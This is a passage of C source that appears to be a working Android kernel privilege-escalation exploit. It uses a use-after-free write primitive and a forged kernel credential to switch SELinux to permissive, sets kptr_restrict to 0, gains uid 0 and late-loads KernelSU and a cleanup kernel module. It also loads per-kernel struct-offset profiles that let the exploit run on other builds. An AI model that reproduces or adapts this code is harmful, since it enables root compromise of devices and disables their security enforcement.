        "        echo \"[caps] fixup: load rc=$RC byte23=$C "
        "policyload $B -> $A\"\n"
        "        if [ \"$RC\" -eq 0 ] && [ -n \"$A\" ] && [ \"$A\" != \"$B\" ]; "
        "then rc=0; break; fi\n"
        "      else\n"
        "        echo '[caps] fixup: cannot read byte 23'\n"
        "      fi\n"
        "    else\n"
        "      echo \"[caps] fixup: bad header [$H]\"\n"
        "    fi\n"
        "  else\n"
        "    echo '[caps] fixup: cat policy failed'\n"
        "  fi\n"
        "  sleep 2\n"
        "  i=$((i + 1))\n"
        "done\n"
        "rm -f \"$P\"\n"
        "echo \"[caps] fixup: rc=$rc\"\n"
        "if [ $rc -eq 0 ]; then\n"
        "  CAPS=\n"
        "  for f in /sys/fs/selinux/policy_capabilities/*; do\n"
        "    CAPS=\"$CAPS ${f##*/}=$(cat \"$f\" 2>/dev/null)\"\n"
        "  done\n"
        "  echo \"[caps] fixup: caps$CAPS\"\n"
        "fi\n"
        "exit $rc\n";
    pid_t p;
    int st = 0;

    p = fork();
    if (p < 0)
    {
        logf("[caps] fixup: fork errno=%d\n", errno);
        return -1;
    }
    if (p == 0)
    {
        /* Same handoff the worker uses for ksud: the forged cred carries the
         * kernel SID, so set exec_sid explicitly to land in shell. */
        int fd = open("/proc/self/attr/exec", O_WRONLY);

        if (fd >= 0)
        {
            ssize_t n = write(fd, "u:r:shell:s0", 12);

            (void)n;
            close(fd);
        }
        execl("/system/bin/sh", "sh", "-c", script, (char *)NULL);
        _exit(127);
    }
    if (waitpid(p, &st, 0) != p)
    {
        logf("[caps] fixup: waitpid errno=%d\n", errno);
        return -1;
    }
    if (!WIFEXITED(st) || WEXITSTATUS(st) != 0)
        return -1;
    return 0;
}

static int ksu_module_visible(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[256];
    int hit = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f))
    {
        if (strstr(line, "kernelsu ") == line)
        {
            hit = 1;
            break;
        }
    }
    fclose(f);
    return hit;
}

/*
 * After the first late-load, wait for kernelsu.ko to appear, run late-load
 * once more (module already loaded -> userspace/manager init only), then let
 * the root worker load zclean itself.  This removes the App's dependency on
 * su/manager being ready during the first run.
 */
static void ksu_second_stage(const char *ksud, char *const kav[], char *const env2[])
{
    int i;

    for (i = 0; i < 200; i++)
    {
        if (ksu_module_visible())
            break;
        usleep(100000);
    }
    if (!ksu_module_visible())
    {
        logf("[caps] kernelsu not visible after wait; skip second late-load\n");
        return;
    }

    logf("[caps] kernelsu visible; second late-load\n");
    {
        pid_t p = fork();

        if (p == 0)
        {
            execve(ksud, kav, env2);
            _exit(127);
        }
        if (p > 0)
            (void)waitpid(p, NULL, 0);
    }
    sleep(1);

    {
        const char *mod = getenv("ZCLEAN");
        FILE *f;
        char pids[2048] = {0};
        char nodes[2048] = {0};
        char line[128];
        char cmd[8192];
        int count = 0;
        size_t po = 0, no = 0;
        int rc;

        if (!mod || !*mod)
        {
            logf("[zclean] ZCLEAN unset; skip\n");
            return;
        }
        f = fopen("/data/local/tmp/98260_held", "r");
        if (!f)
        {
            logf("[zclean] no held file; skip\n");
            return;
        }
        while (fgets(line, sizeof(line), f) && count < 64)
        {
            int pid;
            unsigned long long node;
            int n;

            if (sscanf(line, "%d %llx", &pid, &node) != 2)
                continue;
            n = snprintf(pids + po, sizeof(pids) - po, "%s%d",
                         count ? "," : "", pid);
            if (n < 0 || (size_t)n >= sizeof(pids) - po)
                break;
            po += (size_t)n;
            n = snprintf(nodes + no, sizeof(nodes) - no, "%s0x%llx",
                         count ? "," : "", node);
            if (n < 0 || (size_t)n >= sizeof(nodes) - no)
                break;
            no += (size_t)n;
            count++;
        }
        fclose(f);
        if (!count)
        {
            logf("[zclean] held file empty; skip\n");
            return;
        }
        snprintf(cmd, sizeof(cmd),
                 "%s insmod '%s' pids=%s nodes=%s scan_len=5248",
                 ksud, mod, pids, nodes);
        logf("[zclean] insmod %d pair(s)\n", count);
        rc = system(cmd);
        logf("[zclean] insmod rc=%d\n", rc);
        if (rc == 0)
        {
            int fd;

            unlink("/data/local/tmp/98260_held");
            fd = open("/data/local/tmp/98260_zclean_ok",
                      O_WRONLY | O_CREAT | O_TRUNC, 0666);
            if (fd >= 0)
            {
                dprintf(fd, "%d\n", count);
                close(fd);
            }
        }
    }
}

static int wait_child_main(void)
{
    char ch;
    int hello = CHILD_HELLO;

    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    close(3);
    /*
     * Flip to permissive first, as the fake-cred task: selinuxfs accepts the
     * clean 1-byte write from the kernel SID (CAP_MAC_ADMIN is in the forged
     * cap sets), and every later step -- fork()'s process:fork check, the
     * worker's exec -- then runs with avc denials skipped.  Without this the
     * fork below is denied as soon as the device is Enforcing.
     */
    int se_rc = -1, se_errno = 0;
    {
        int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

        if (ef >= 0)
        {
            se_rc = (int)write(ef, "0", 1);
            se_errno = errno;
            close(ef);
        }
        else
            se_errno = errno;
        logf("[caps] child setenforce rc=%d errno=%d\n", se_rc, se_errno);
    }
    /*
     * The fake cred rewrote only task->cred; task->real_cred still points at
     * the shell cred.  A direct execve() would hit commit_creds()'s
     * BUG_ON(task->cred != task->real_cred).  Fork first: copy_creds()
     * creates a fresh cred from task->cred and installs it as both
     * real_cred and cred, so the worker's exec is consistent.
     */
    {
        /*
         * The manager's ksud can come from anywhere the caller picked
         * (the app copies it out of the chosen manager into its own data
         * dir); KSUD overrides the legacy /data/local/tmp/ksud.
         */
        const char *ksud = getenv("KSUD");

        if (!ksud || !*ksud)
            ksud = "/data/local/tmp/ksud";
        logf("[caps] ksud path=%s\n", ksud);
        char *const kav[] = {
            (char *)ksud, (char *)"late-load",
            (char *)"--kmi", (char *)"android13-5.15",
            (char *)"--allow-shell", NULL};
        char *const env2[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            (char *)"RUST_BACKTRACE=1", (char *)"RUST_LOG=trace",
            NULL};
        pid_t w;

        /* Global knobs: do them once, as the fake-cred task. */
        {
            int kf = open("/proc/sys/kernel/kptr_restrict", O_WRONLY);

            if (kf >= 0)
            {
                ssize_t kw = write(kf, "0\n", 2);

                close(kf);
                (void)kw;
            }
        }
        {
            int cf = open("/sys/fs/selinux/checkreqprot", O_WRONLY);

            if (cf >= 0)
            {
                ssize_t cw = write(cf, "0", 1);

                close(cf);
                (void)cw;
            }
        }

        w = fork();
        if (w < 0)
        {
            struct child_report rep;

            rep.se_rc = se_rc;
            rep.se_errno = se_errno;
            rep.worker = -errno;
            (void)write(4, &rep, sizeof(rep));
            _exit(9);
        }
        if (w == 0)
        {
            /* Worker: fork's copy_creds() made cred == real_cred, so
             * setres[ug]id() can commit a genuine uid/gid-0 cred without
             * tripping commit_creds()'s BUG_ON.  The user pointer still
             * addresses the page-local fake user_struct (+0x50 == 0), which
             * is exactly what vr's deep check wants. */
            close(4);
            {
                int lf = open("/data/local/tmp/98260_ksud.log",
                              O_WRONLY | O_CREAT | O_TRUNC, 0666);

                if (lf >= 0)
                {
                    (void)dup2(lf, 1);
                    (void)dup2(lf, 2);
                    dprintf(lf, "[timer] ksud=%s\n", ksud);
                    if (lf > 2)
                        close(lf);
                }
            }
            if (syscall(SYS_setresgid, 0, 0, 0) != 0 ||
                syscall(SYS_setresuid, 0, 0, 0) != 0)
                _exit(9);
            /*
             * Clean 1-byte setenforce(0).  The forged cred carries the kernel
             * SID and CAP_MAC_ADMIN, so selinuxfs accepts this from userspace;
             * it only flips the enforcing byte instead of using the 8-byte UAF
             * store that also clobbered the policycap bytes and broke ordinary
             * sockets once KSU restored enforcing after late-load.
             */
            {
                int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

                if (ef >= 0)
                {
                    ssize_t en = write(ef, "0", 1);

                    close(ef);
                    if (en != 1)
                        logf("[caps] worker setenforce rc=%zd errno=%d\n",
                             en, errno);
                }
                else
                    logf("[caps] worker open enforce errno=%d\n", errno);
            }
            /* Policy fixup: dump the live policy, set the Android netlink
             * config bits and load it back, so policy_commit repairs the
             * policycap bytes selwrite clobbered.  Only valid while
             * permissive, and only before ksud swaps the policy pointer. */
            (void)selinux_reload_policy();
            {
                int ef = open("/proc/self/attr/exec", O_WRONLY);

                if (ef >= 0)
                {
                    ssize_t en = write(ef, "u:r:shell:s0", 12);

                    close(ef);
                    (void)en;
                }
            }
            /*
             * Diagnostic wrapper: exec ksud in a child so the worker can
             * report its exit status and append dmesg to the same log.  A
             * working late-load daemonizes; the wrapper still exits only
             * after waitpid() on the direct child.
             */
            (void)system(
                "sh -c 'echo ---kallsyms; "
                "grep -E \" (module_layout|kallsyms_lookup_name|commit_creds|"
                "init_task|__tracepoint_initcall_finish)$\" /proc/kallsyms "
                "2>&1 | head -20; "
                "echo ---modules; grep -E \"hooks_defend|(^| )vr \" "
                "/proc/modules 2>&1; "
                "echo ---sections; ls -l /sys/module/hooks_defend/sections "
                "2>&1 | head -20; "
                "echo ---kptr; cat /proc/sys/kernel/kptr_restrict 2>&1' "
                ">> /data/local/tmp/98260_ksud.log 2>&1");
            if (!getenv("KSUD_NOWRAP"))
            {
                pid_t kp = fork();

                if (kp == 0)
                {
                    execve(ksud, kav, env2);
                    {
                        int ee = errno;
                        int lf = open("/data/local/tmp/98260_ksud.log",
                                      O_WRONLY | O_CREAT | O_APPEND, 0666);

                        if (lf >= 0)
                        {
                            dprintf(lf, "[timer] execve(%s) failed: %s (%d)\n",
                                    ksud, strerror(ee), ee);
                            close(lf);
                        }
                        _exit(127);
                    }
                }
                if (kp > 0)
                {
                    int st = 0;
                    int lf = open("/data/local/tmp/98260_ksud.log",
                                  O_WRONLY | O_CREAT | O_APPEND, 0666);

                    (void)waitpid(kp, &st, 0);
                    if (lf >= 0)
                    {
                        dprintf(lf, "[timer] ksud exit=%#x\n", st);
                        close(lf);
                    }
                    sleep(2);
                    {
                        pid_t dp = fork();

                        if (dp == 0)
                        {
                            int df = open("/data/local/tmp/98260_ksud.log",
                                          O_WRONLY | O_CREAT | O_APPEND, 0666);

                            if (df >= 0)
                            {
                                (void)dup2(df, 1);
                                (void)dup2(df, 2);
                                if (df > 2)
                                    close(df);
                            }
                            execl("/system/bin/dmesg", "dmesg", "-t", NULL);
                            _exit(1);
                        }
                        if (dp > 0)
                            (void)waitpid(dp, NULL, 0);
                    }
                    {
                        pid_t lp = fork();

                        if (lp == 0)
                        {
                            int lf = open("/data/local/tmp/98260_ksud.log",
                                          O_WRONLY | O_CREAT | O_APPEND, 0666);

                            if (lf >= 0)
                            {
                                (void)dup2(lf, 1);
                                (void)dup2(lf, 2);
                                if (lf > 2)
                                    close(lf);
                            }
                            execl("/system/bin/sh", "sh", "-c",
                                  "echo '--- logcat ---'; "
                                  "logcat -d -t 800 2>/dev/null | "
                                  "grep -iE 'ksud|kernelsu|module|finit|late-load' | tail -80; "
                                  "echo '--- ksu dir ---'; "
                                  "ls -l /data/adb/ksu /data/adb/ksu/log 2>&1 | head -40",
                                  NULL);
                            _exit(1);
                        }
                        if (lp > 0)
                            (void)waitpid(lp, NULL, 0);
                    }
                    _exit(0);
                }
            }
            execve(ksud, kav, env2);
            {
                int ee = errno;
                int lf = open("/data/local/tmp/98260_ksud.log",
                              O_WRONLY | O_CREAT | O_APPEND, 0666);

                if (lf >= 0)
                {
                    dprintf(lf, "[timer] execve(%s) failed: %s (%d)\n",
                            ksud, strerror(ee), ee);
                    close(lf);
                }
                _exit(127);
            }
        }
        /* Fake-cred task: report setenforce/fork result and exit.  This task
         * never calls commit_creds(); the exploit parent keeps the page. */
        {
            struct child_report rep;

            rep.se_rc = se_rc;
            rep.se_errno = se_errno;
            rep.worker = w;
            (void)write(4, &rep, sizeof(rep));
        }
        _exit(0);
    }

    _exit(9);
}




static int selinux_enforcing_now(void)
{
    char b[8] = {0};
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    int n;

    if (fd < 0)
        return -1;
    n = (int)read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    return b[0] == '0' ? 0 : 1;
}

/* attr/current is only readable while selinux_state.initialized (bool, so
 * the kernel tests bit 0) is true.  This is the userspace oracle for mode 4
 * and mode 5. */
static int selinux_ready_now(void)
{
    char b[8];
    int fd = open("/proc/self/attr/current", O_RDONLY);
    int n;

    if (fd < 0)
        return 0;
    n = (int)read(fd, b, sizeof(b) - 1);
    close(fd);
    return n > 0;
}

/*
 * Make SELinux permissive and keep the state's policycap bytes sane.
 *
 * The write primitive boots SELinux out of a global structure with an
 * 8-byte rb_erase() store, and every field it lands on is a C bool that the
 * kernel reads with a bit-0 test:
 *
 *   selinux_state+0  enforcing        (mode 4: P&0xff == 0)
 *   selinux_state+1  checkreqprot    (mode 4: (P>>8)&0xff, bit0 always 0)
 *   selinux_state+2  initialized     (mode 4: (P>>16)&0xff -> needs bit 17
 *                                    of P set, hence the odd-byte-2 filter)
 *   selinux_state+8  policycap[5] = nnp_nosuid_transition
 *   selinux_state+9  policycap[6] = genfs_seclabel_symlinks
 *
 * mode 4 does not touch +8/+9.  A leftover write that zeroed them (the old
 * B repair: 8 bytes of 1 at +2) makes check_nnp_nosuid() skip the avc path
 * and fall back to security_bounded_transition(kernel -> shell), which the
 * policy rejects, so the worker's execve() returns EACCES.  mode 5 repairs
 * that by writing P|3 at +2: initialized=3 (bit0 set) and +8/+9=0xff.
 *
 * Each round plants until the userspace oracle agrees; a plant whose page
 * does not satisfy the byte filters is dropped and retried by
 * stage_write_retry().  On a fresh boot this normally costs one mode-4
 * plant plus the explicit mode-5 repair.
 */
static void selinux_ensure(unsigned char *raw, int repair_caps)
{
    const struct plant_rel sel = {g_prof.selinux_state, 0};
    const struct plant_rel sel_init = {g_prof.selinux_state, 2};
    int enf = -1, rdy = 0;

    for (int round = 1; round <= 6; round++)
    {
        enf = selinux_enforcing_now();
        rdy = selinux_ready_now();
        logf("[selinux] round %d enforcing=%d ready=%d\n", round, enf, rdy);
        if (enf == 0 && rdy)
            break;
        if (enf != 0)
            (void)stage_write_retry(0, &sel, 4, "selinux_w1", raw, 12, NULL);
        else
            (void)stage_write_retry(0, &sel_init, 5, "selinux_init", raw,
                                    12, NULL);
    }
    enf = selinux_enforcing_now();
    rdy = selinux_ready_now();
    if (!rdy || enf > 0)
        park_forever("selinux permissive not reached");
    if (repair_caps)
    {
        int fixed = 0;

        /*
         * mode 5 writes (p|3) at selinux_state+2.  The byte that lands on
         * policycap[3] (always_check_network, state+6) is (p >> 32), and the
         * kernel tests its bit 0 (selinux_ip_postroute: ldarb/tbnz).  A page
         * whose direct-map address has bit32 set therefore turns the
         * capability on, and once enforcing comes back every unlabeled packet
         * is checked and denied (netd/mdnsd -> no network).  Retry the plant
         * until the value actually written has bit32 clear.
         */
        for (int i = 0; i < 12 && !fixed; i++)
        {
            struct plant_res r;

            memset(&r, 0, sizeof(r));
            if (stage_write_retry(0, &sel_init, 5, "selinux_caps", raw, 12,
                                  &r) != STAGE_OK)
                continue;
            if (((r.w >> 32) & 1ULL) == 0)
            {
                fixed = 1;
                logf("[selinux] caps p=%#llx bit32=0 ok\n", r.w);
            }
            else
                logf("[selinux] caps p=%#llx bit32=1; retry\n", r.w);
        }
        if (!fixed)
            park_forever("selinux policycap repair failed");
    }
    logf("[selinux] enforcing=%d ready=%d caps_repair=%d\n", enf, rdy,
         repair_caps);
}

static char *prof_trim(char *s)
{
    char *e;

    while (*s == ' ' || *s == '\t')
        s++;
    e = s + strlen(s);
    while (e > s && (e[-1] == ' ' || e[-1] == '\t' || e[-1] == '\n' ||
                     e[-1] == '\r'))
        *--e = 0;
    if (s[0] == '"' && e > s + 1 && e[-1] == '"')
    {
        s[e - s - 1] = 0;
        s++;
    }
    return s;
}

enum
{
    LF_TASK_CRED = 1u << 0,
    LF_TASK_REAL_CRED = 1u << 1,
    LF_TASK_SECCOMP = 1u << 2,
    LF_TASK_COMM = 1u << 3,
    LF_CRED_SIZE = 1u << 4,
    LF_CRED_UID = 1u << 5,
    LF_CRED_GID = 1u << 6,
    LF_CRED_SUID = 1u << 7,
    LF_CRED_SGID = 1u << 8,
    LF_CRED_EUID = 1u << 9,
    LF_CRED_EGID = 1u << 10,
    LF_CRED_FSUID = 1u << 11,
    LF_CRED_FSGID = 1u << 12,
    LF_CRED_SECUREBITS = 1u << 13,
    LF_CRED_CAP_INHERITABLE = 1u << 14,
    LF_CRED_CAP_PERMITTED = 1u << 15,
    LF_CRED_CAP_EFFECTIVE = 1u << 16,
    LF_CRED_CAP_BSET = 1u << 17,
    LF_CRED_CAP_AMBIENT = 1u << 18,
    LF_CRED_SECURITY = 1u << 19,
    LF_CRED_USER = 1u << 20,
    LF_CRED_USER_NS = 1u << 21,
    LF_CRED_UCOUNTS = 1u << 22,
    LF_CRED_GROUP_INFO = 1u << 23,
    LF_KITIMER_SIZE = 1u << 24,
    LF_KITIMER_CPU_NODE = 1u << 25,
    LF_CRED_REQ = 1u << 26,
    LF_CRED_ALLOC = 1u << 27,
    LF_PAD_COUNT = 1u << 28,
    LF_POST_COUNT = 1u << 29,
    LF_FILL_COUNT = 1u << 30,
    LF_HAS_UCOUNTS = 1u << 31,
};

struct pd_layout
{
    unsigned int task_cred;
    unsigned int task_real_cred;
    unsigned int task_seccomp;
    unsigned int task_comm;
    unsigned int cred_size;
    unsigned int cred_uid;
    unsigned int cred_gid;
    unsigned int cred_suid;
    unsigned int cred_sgid;
    unsigned int cred_euid;
    unsigned int cred_egid;
    unsigned int cred_fsuid;
    unsigned int cred_fsgid;
    unsigned int cred_securebits;
    unsigned int cred_cap_inheritable;
    unsigned int cred_cap_permitted;
    unsigned int cred_cap_effective;
    unsigned int cred_cap_bset;
    unsigned int cred_cap_ambient;
    unsigned int cred_security;
    unsigned int cred_user;
    unsigned int cred_user_ns;
    unsigned int cred_ucounts;
    unsigned int cred_group_info;
    unsigned int kitimer_size;
    unsigned int kitimer_cpu_node;
    unsigned int cred_req;
    unsigned int cred_alloc;
    unsigned int pad_count;
    unsigned int post_count;
    unsigned int fill_count;
};

static unsigned int align64_u32(unsigned int value)
{
    return (value + 0x3fu) & ~0x3fu;
}

/*
 * Load a profile emitted by stellar-extract / tools/mkprofile.py.
 *
 *   schema 1: only symbols and the two kmem sites are taken from the file.
 *             The layout fields must equal this binary's compile-time
 *             constants; a mismatch aborts because a wrong fake-cred or
 *             seccomp offset would panic the kernel.
 *   schema 2: the whole task/cred/k_itimer layout, sizes and allocator hints
 *             are taken from the file.  This is what a BTF-less kernel needs.
 *             Values are range-checked before they are allowed to reach the
 *             payload builder.
 */
static int profile_load(const char *path)
{
    FILE *f = fopen(path, "r");
    struct utsname un;
    char line[512];
    char rel[128] = {0};
    unsigned long long base = 0, sel = 0, uns = 0, unc = 0, grp = 0;
    unsigned long long tsite = 0, tsite_task = 0;
    unsigned long long tlow = 0, tsklow = 0, bytes = 0;
    unsigned int schema = 1, have = 0;
    int have_sel = 0, have_uns = 0, have_unc = 0, have_grp = 0;
    int has_unc_flag = -1;
    int bad_layout = 0;
    struct pd_layout lay;
    memset(&lay, 0, sizeof(lay));

    if (!f)
    {
        fprintf(stderr, "profile: cannot open %s: %s\n", path,
                strerror(errno));
        return -1;
    }
    while (fgets(line, sizeof(line), f))
    {
        char *eq, *k, *v;
        char *hash = strchr(line, '#');

        if (hash)
            *hash = 0;
        eq = strchr(line, '=');
        if (!eq)
            continue;
        *eq = 0;
        k = prof_trim(line);
        v = prof_trim(eq + 1);
        if (!*k)
            continue;
#define LAYOUT_READ(key, member, bit)                                         \
    if (!strcmp(k, key))                                                      \
    {                                                                         \
        lay.member = (unsigned int)strtoull(v, NULL, 0);                      \
        have |= (bit);                                                        \
        continue;                                                             \
    }
        LAYOUT_READ("task_cred", task_cred, LF_TASK_CRED);
        LAYOUT_READ("task_real_cred", task_real_cred, LF_TASK_REAL_CRED);
        LAYOUT_READ("task_seccomp", task_seccomp, LF_TASK_SECCOMP);
        LAYOUT_READ("task_comm", task_comm, LF_TASK_COMM);
        LAYOUT_READ("cred_size", cred_size, LF_CRED_SIZE);
        LAYOUT_READ("cred_uid", cred_uid, LF_CRED_UID);
        LAYOUT_READ("cred_gid", cred_gid, LF_CRED_GID);
        LAYOUT_READ("cred_suid", cred_suid, LF_CRED_SUID);
        LAYOUT_READ("cred_sgid", cred_sgid, LF_CRED_SGID);
        LAYOUT_READ("cred_euid", cred_euid, LF_CRED_EUID);
        LAYOUT_READ("cred_egid", cred_egid, LF_CRED_EGID);
        LAYOUT_READ("cred_fsuid", cred_fsuid, LF_CRED_FSUID);
        LAYOUT_READ("cred_fsgid", cred_fsgid, LF_CRED_FSGID);
        LAYOUT_READ("cred_securebits", cred_securebits, LF_CRED_SECUREBITS);
        LAYOUT_READ("cred_cap_inheritable", cred_cap_inheritable,
                    LF_CRED_CAP_INHERITABLE);
        LAYOUT_READ("cred_cap_permitted", cred_cap_permitted,
                    LF_CRED_CAP_PERMITTED);
        LAYOUT_READ("cred_cap_effective", cred_cap_effective,
                    LF_CRED_CAP_EFFECTIVE);
        LAYOUT_READ("cred_cap_bset", cred_cap_bset, LF_CRED_CAP_BSET);
        LAYOUT_READ("cred_cap_ambient", cred_cap_ambient,
                    LF_CRED_CAP_AMBIENT);
        LAYOUT_READ("cred_security", cred_security, LF_CRED_SECURITY);
        LAYOUT_READ("cred_user", cred_user, LF_CRED_USER);
        LAYOUT_READ("cred_user_ns", cred_user_ns, LF_CRED_USER_NS);
        LAYOUT_READ("cred_ucounts", cred_ucounts, LF_CRED_UCOUNTS);
        LAYOUT_READ("cred_group_info", cred_group_info, LF_CRED_GROUP_INFO);
        LAYOUT_READ("kitimer_size", kitimer_size, LF_KITIMER_SIZE);
        LAYOUT_READ("kitimer_cpu_node", kitimer_cpu_node,
                    LF_KITIMER_CPU_NODE);
        LAYOUT_READ("cred_req", cred_req, LF_CRED_REQ);
        LAYOUT_READ("cred_alloc", cred_alloc, LF_CRED_ALLOC);
        LAYOUT_READ("pad_count", pad_count, LF_PAD_COUNT);
        LAYOUT_READ("post_count", post_count, LF_POST_COUNT);
        LAYOUT_READ("fill_count", fill_count, LF_FILL_COUNT);
#undef LAYOUT_READ
        if (!strcmp(k, "schema"))
            schema = (unsigned int)strtoul(v, NULL, 0);
        else if (!strcmp(k, "cred_has_ucounts"))
        {
            has_unc_flag = atoi(v) != 0;
            have |= LF_HAS_UCOUNTS;
        }
        else if (!strcmp(k, "release"))
            snprintf(rel, sizeof(rel), "%s", v);
        else if (!strcmp(k, "kimage_text_base"))
            base = strtoull(v, NULL, 0);
        else if (!strcmp(k, "off_selinux_enforcing"))
        {
            sel = strtoull(v, NULL, 0);
            have_sel = 1;
        }
        else if (!strcmp(k, "off_init_user_ns"))
        {
            uns = strtoull(v, NULL, 0);
            have_uns = 1;
        }
        else if (!strcmp(k, "off_init_ucounts"))
        {
            unc = strtoull(v, NULL, 0);
            have_unc = 1;
        }
        else if (!strcmp(k, "off_init_groups"))
        {
            grp = strtoull(v, NULL, 0);
            have_grp = 1;
        }
        else if (!strcmp(k, "timer_alloc_site"))
            tsite = strtoull(v, NULL, 0);
        else if (!strcmp(k, "task_alloc_site"))
            tsite_task = strtoull(v, NULL, 0);
        else if (!strcmp(k, "timer_alloc_low21"))
            tlow = strtoull(v, NULL, 0);
        else if (!strcmp(k, "task_alloc_low21"))
            tsklow = strtoull(v, NULL, 0);
        else if (!strcmp(k, "task_alloc_bytes"))
            bytes = strtoull(v, NULL, 0);
    }
    fclose(f);

    if (schema > 2)
    {
        fprintf(stderr, "profile: unsupported schema %u\n", schema);
        return -1;
    }

    if (schema <= 1)
    {
        /* The 5.15 layout is part of this binary's ABI. */
#define LAYOUT_MATCH(member, bit, want)                                       \
        if ((have & (bit)) && lay.member != (unsigned int)(want))             \
            bad_layout = 1;
        LAYOUT_MATCH(task_cred, LF_TASK_CRED, TASK_CRED);
        LAYOUT_MATCH(task_seccomp, LF_TASK_SECCOMP, TASK_SECCOMP);
        LAYOUT_MATCH(cred_size, LF_CRED_SIZE, CRED_SIZE);
        LAYOUT_MATCH(cred_uid, LF_CRED_UID, CRED_UID);
        LAYOUT_MATCH(cred_euid, LF_CRED_EUID, CRED_EUID);
        LAYOUT_MATCH(cred_cap_inheritable, LF_CRED_CAP_INHERITABLE,
                     CRED_CAP_INHERITABLE);
        LAYOUT_MATCH(cred_cap_permitted, LF_CRED_CAP_PERMITTED,
                     CRED_CAP_PERMITTED);
        LAYOUT_MATCH(cred_cap_effective, LF_CRED_CAP_EFFECTIVE,
                     CRED_CAP_EFFECTIVE);
        LAYOUT_MATCH(cred_cap_bset, LF_CRED_CAP_BSET, CRED_CAP_BSET);
        LAYOUT_MATCH(cred_cap_ambient, LF_CRED_CAP_AMBIENT, CRED_CAP_AMBIENT);
        LAYOUT_MATCH(cred_security, LF_CRED_SECURITY, CRED_SECURITY);
        LAYOUT_MATCH(cred_user, LF_CRED_USER, CRED_USER);
        LAYOUT_MATCH(cred_user_ns, LF_CRED_USER_NS, CRED_USER_NS);
        LAYOUT_MATCH(cred_ucounts, LF_CRED_UCOUNTS, CRED_UCOUNTS);
        LAYOUT_MATCH(cred_group_info, LF_CRED_GROUP_INFO, CRED_GROUP_INFO);
        LAYOUT_MATCH(kitimer_size, LF_KITIMER_SIZE, KITIMER_SIZE);
        LAYOUT_MATCH(kitimer_cpu_node, LF_KITIMER_CPU_NODE,
                     KITIMER_IT_CPU_NODE);
#undef LAYOUT_MATCH
        if (bad_layout)
        {
            fprintf(stderr,
                    "profile: struct layout does not match this binary\n");
            return -1;
        }
        has_unc_flag = 1;
    }
    else
    {
        unsigned int required =
            LF_TASK_CRED | LF_TASK_SECCOMP | LF_CRED_SIZE | LF_CRED_UID |
            LF_CRED_EUID | LF_CRED_CAP_INHERITABLE | LF_CRED_CAP_PERMITTED |
            LF_CRED_CAP_EFFECTIVE | LF_CRED_CAP_BSET | LF_CRED_CAP_AMBIENT |
            LF_CRED_SECURITY | LF_CRED_USER | LF_CRED_GROUP_INFO |
            LF_KITIMER_SIZE | LF_KITIMER_CPU_NODE;

        if ((have & required) != required)
        {
            fprintf(stderr, "profile: schema 2 missing layout fields in %s\n",
                    path);
            return -1;
        }
        if (!(have & LF_TASK_REAL_CRED))
            lay.task_real_cred = lay.task_cred - 8;
        if (!(have & LF_CRED_GID))
            lay.cred_gid = lay.cred_uid + 4;
        if (!(have & LF_CRED_SUID))
            lay.cred_suid = lay.cred_uid + 8;
        if (!(have & LF_CRED_SGID))
            lay.cred_sgid = lay.cred_uid + 0xc;
        if (!(have & LF_CRED_EGID))
            lay.cred_egid = lay.cred_euid + 4;
        if (!(have & LF_CRED_FSUID))
            lay.cred_fsuid = lay.cred_euid + 8;
        if (!(have & LF_CRED_FSGID))
            lay.cred_fsgid = lay.cred_euid + 0xc;
        if (!(have & LF_CRED_SECUREBITS))
            lay.cred_securebits = lay.cred_uid + 0x20;
        if (!(have & LF_CRED_CAP_INHERITABLE))
            lay.cred_cap_inheritable = lay.cred_uid + 0x24;
        if (!(have & LF_CRED_CAP_PERMITTED))
            lay.cred_cap_permitted = lay.cred_uid + 0x2c;
        if (!(have & LF_CRED_CAP_EFFECTIVE))
            lay.cred_cap_effective = lay.cred_uid + 0x34;
        if (!(have & LF_CRED_CAP_BSET))
            lay.cred_cap_bset = lay.cred_uid + 0x3c;
        if (!(have & LF_CRED_CAP_AMBIENT))
            lay.cred_cap_ambient = lay.cred_uid + 0x44;
        if (!(have & LF_CRED_SECURITY))
            lay.cred_security = lay.cred_user - 8;

        if (has_unc_flag < 0)
            has_unc_flag = (have & LF_CRED_UCOUNTS) && lay.cred_ucounts != 0;
        if (has_unc_flag)
        {
            if (!(have & LF_CRED_UCOUNTS) || !lay.cred_ucounts)
            {
                fprintf(stderr,
                        "profile: cred_has_ucounts=1 needs cred_ucounts\n");
                return -1;
            }
        }
        else
        {
            lay.cred_ucounts = 0;
        }
        if (!(have & LF_CRED_USER_NS))
            lay.cred_user_ns = (has_unc_flag ? lay.cred_ucounts
                                             : lay.cred_group_info) - 8;
        if (!(have & LF_CRED_REQ))
            lay.cred_req = (lay.cred_size == CRED_SIZE) ? (unsigned int)CRED_REQ
                                                        : lay.cred_size;
        if (!(have & LF_CRED_ALLOC))
            lay.cred_alloc = (lay.cred_size == CRED_SIZE)
                                 ? (unsigned int)CRED_ALLOC
                                 : align64_u32(lay.cred_size);
        if (!(have & LF_PAD_COUNT))
            lay.pad_count = g_prof.pad_count;
        if (!(have & LF_POST_COUNT))
            lay.post_count = g_prof.post_count;
        if (!(have & LF_FILL_COUNT))
            lay.fill_count = g_prof.fill_count;

        /* Range checks: a bad fake-cred offset is a kernel panic, not a
         * failed run, so reject anything outside the 5.10/5.15 families. */
        if (lay.task_cred < 0x100 || lay.task_cred > 0x4000 ||
            (lay.task_cred & 7) || lay.task_real_cred + 8 != lay.task_cred ||
            lay.task_seccomp < 0x100 || lay.task_seccomp > 0x4000 ||
            (lay.task_seccomp & 3) ||
            (lay.task_comm && (lay.task_comm < 0x100 ||
                               lay.task_comm > 0x4000 ||
                               (lay.task_comm & 7))))
        {
            fprintf(stderr, "profile: schema 2 task layout out of range\n");
            return -1;
        }
        if (lay.cred_size < 0x80 || lay.cred_size > 0x400 ||
            (lay.cred_size & 7))
        {
            fprintf(stderr, "profile: schema 2 cred_size out of range\n");
            return -1;
        }
#define CRED_FITS(value) ((value) + 8 <= lay.cred_size)
